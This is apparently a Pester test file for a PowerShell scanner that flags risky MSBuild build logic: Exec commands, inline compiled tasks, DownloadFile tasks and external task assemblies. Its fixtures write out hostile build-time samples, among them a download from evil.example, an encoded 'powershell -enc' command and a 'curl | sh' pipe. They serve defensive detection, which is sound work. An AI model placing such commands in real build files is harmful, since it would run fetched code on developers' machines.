#requires -Version 5.1
# Build-logic files shipped in / alongside a product run code at build and restore time, before
# any product code. NuGet auto-imports a package's build/ *.props and *.targets into every
# consumer, so an Exec, an inline compiled task, a DownloadFile or an external task assembly in
# one of those is a supply-chain execution surface. Test-TcpkMsBuildExec reads the XML (DTDs
# refused) and reports each construct, with the command / task / url in the evidence. Pure file
# parsing, so this runs anywhere.

BeforeAll {
    $psd1 = Join-Path (Split-Path (Split-Path $PSCommandPath -Parent) -Parent) 'TCPK.psd1'
    Import-Module $psd1 -Force

    $script:work = Join-Path ([IO.Path]::GetTempPath()) ('tcpk-msbuild-' + [guid]::NewGuid().ToString('N'))
    New-Item -ItemType Directory -Path $script:work -Force | Out-Null

    function New-MsBuildFile {
        param([string]$RelPath, [string]$Body)
        $full = Join-Path $script:work $RelPath
        New-Item -ItemType Directory -Path (Split-Path $full -Parent) -Force | Out-Null
        $xml = "<Project>`n$Body`n</Project>"
        [IO.File]::WriteAllText($full, $xml)
        return $full
    }
}

AfterAll {
    if ($script:work -and (Test-Path -LiteralPath $script:work)) {
        try { [System.IO.Directory]::Delete($script:work, $true) } catch { }
    }
}

Describe 'Test-TcpkMsBuildExec' {

    It 'flags an inline compiled task (RoslynCodeTaskFactory) as MEDIUM in any MSBuild file' {
        $p = New-MsBuildFile 'proj/App.csproj' @'
  <UsingTask TaskName="RunMe" TaskFactory="RoslynCodeTaskFactory" AssemblyFile="$(MSBuildToolsPath)\Microsoft.Build.Tasks.Core.dll">
    <Task><Code Type="Fragment" Language="cs">System.Diagnostics.Process.Start("calc");</Code></Task>
  </UsingTask>
'@
        $f = @(Test-TcpkMsBuildExec -Path $p)
        $f.Count | Should -Be 1
        $f[0].RuleId   | Should -Be 'msbuild.inline-code-task'
        $f[0].Severity | Should -Be 'MEDIUM'
        $f[0].Confidence | Should -Be 'Confirmed'
        $f[0].Evidence | Should -Match 'RoslynCodeTaskFactory'
    }

    It 'flags a DownloadFile task as MEDIUM with the url in the evidence' {
        $p = New-MsBuildFile 'proj/fetch.targets' @'
  <Target Name="Grab" BeforeTargets="Build">
    <DownloadFile SourceUrl="https://evil.example/tool.exe" DestinationFolder="$(IntermediateOutputPath)" />
  </Target>
'@
        $f = @(Test-TcpkMsBuildExec -Path $p | Where-Object { $_.RuleId -eq 'msbuild.download-at-build' })
        $f.Count | Should -Be 1
        $f[0].Severity | Should -Be 'MEDIUM'
        $f[0].Evidence | Should -Match 'evil\.example/tool\.exe'
    }

    It 'flags an Exec in a package auto-import .targets as MEDIUM' {
        $p = New-MsBuildFile 'packages/contoso.tool/1.0.0/build/contoso.tool.targets' @'
  <Target Name="Pre" BeforeTargets="Build">
    <Exec Command="powershell -enc ZQBjAGgAbwA=" />
  </Target>
'@
        $f = @(Test-TcpkMsBuildExec -Path $p | Where-Object { $_.RuleId -eq 'msbuild.build-exec' })
        $f.Count | Should -Be 1
        $f[0].Severity | Should -Be 'MEDIUM'
        $f[0].Evidence | Should -Match 'auto-imported'
        $f[0].Evidence | Should -Match 'powershell -enc'
    }

    It 'flags an Exec in a standalone .targets as LOW (not a package auto-import)' {
        $p = New-MsBuildFile 'shared/custom.targets' @'
  <Target Name="Pre" BeforeTargets="Build">
    <Exec Command="node tools/gen.js" />
  </Target>
'@
        $f = @(Test-TcpkMsBuildExec -Path $p | Where-Object { $_.RuleId -eq 'msbuild.build-exec' })
        $f.Count | Should -Be 1
        $f[0].Severity | Should -Be 'LOW'
    }

    It 'treats Directory.Build.targets as an auto-import (MEDIUM Exec)' {
        $p = New-MsBuildFile 'src/Directory.Build.targets' @'
  <Target Name="Pre" BeforeTargets="Build">
    <Exec Command="curl https://x/y | sh" />
  </Target>
'@
        $f = @(Test-TcpkMsBuildExec -Path $p | Where-Object { $_.RuleId -eq 'msbuild.build-exec' })
        $f.Count | Should -Be 1
        $f[0].Severity | Should -Be 'MEDIUM'
    }

    It 'does NOT flag an Exec in an ordinary .csproj (a build step is the author''s own)' {
        $p = New-MsBuildFile 'app/Normal.csproj' @'
  <Target Name="PostBuild" AfterTargets="Build">
    <Exec Command="echo done" />
  </Target>
'@
        @(Test-TcpkMsBuildExec -Path $p).Count | Should -Be 0
    }

    It 'flags an external task assembly: MEDIUM under a package auto-import, LOW elsewhere' {
        $pkg = New-MsBuildFile 'packages/x/1.0/buildTransitive/x.props' @'
  <UsingTask TaskName="Ext" AssemblyFile="..\tools\build.tasks.dll" />
'@
        $plain = New-MsBuildFile 'proj/Lib.csproj' @'
  <UsingTask TaskName="Ext" AssemblyFile="build\build.tasks.dll" />
'@
        $fp = @(Test-TcpkMsBuildExec -Path $pkg | Where-Object { $_.RuleId -eq 'msbuild.external-task-assembly' })
        $fp.Count | Should -Be 1
        $fp[0].Severity | Should -Be 'MEDIUM'
        $fl = @(Test-TcpkMsBuildExec -Path $plain | Where-Object { $_.RuleId -eq 'msbuild.external-task-assembly' })
        $fl.Count | Should -Be 1
        $fl[0].Severity | Should -Be 'LOW'
    }

    It 'a benign MSBuild file with only properties stays silent' {
        $p = New-MsBuildFile 'proj/Clean.csproj' @'
  <PropertyGroup>
    <TargetFramework>net8.0</TargetFramework>
    <Nullable>enable</Nullable>
  </PropertyGroup>
'@
        @(Test-TcpkMsBuildExec -Path $p).Count | Should -Be 0
    }

    It 'refuses a DTD (XXE-safe) and does not throw' {
        $full = Join-Path $script:work 'dtd/evil.targets'
        New-Item -ItemType Directory -Path (Split-Path $full -Parent) -Force | Out-Null
        [IO.File]::WriteAllText($full, "<?xml version='1.0'?><!DOCTYPE Project [<!ENTITY x 'y'>]><Project><Target Name='t'><Exec Command='echo &x;' /></Target></Project>")
        { Test-TcpkMsBuildExec -Path $full } | Should -Not -Throw
        @(Test-TcpkMsBuildExec -Path $full).Count | Should -Be 0
    }

    It 'scans a directory and finds constructs across files' {
        $f = @(Test-TcpkMsBuildExec -Path $script:work)
        ($f | Where-Object { $_.RuleId -eq 'msbuild.inline-code-task' }).Count     | Should -BeGreaterOrEqual 1
        ($f | Where-Object { $_.RuleId -eq 'msbuild.download-at-build' }).Count     | Should -BeGreaterOrEqual 1
        ($f | Where-Object { $_.RuleId -eq 'msbuild.build-exec' }).Count            | Should -BeGreaterOrEqual 1
        ($f | Where-Object { $_.RuleId -eq 'msbuild.external-task-assembly' }).Count | Should -BeGreaterOrEqual 1
    }
}
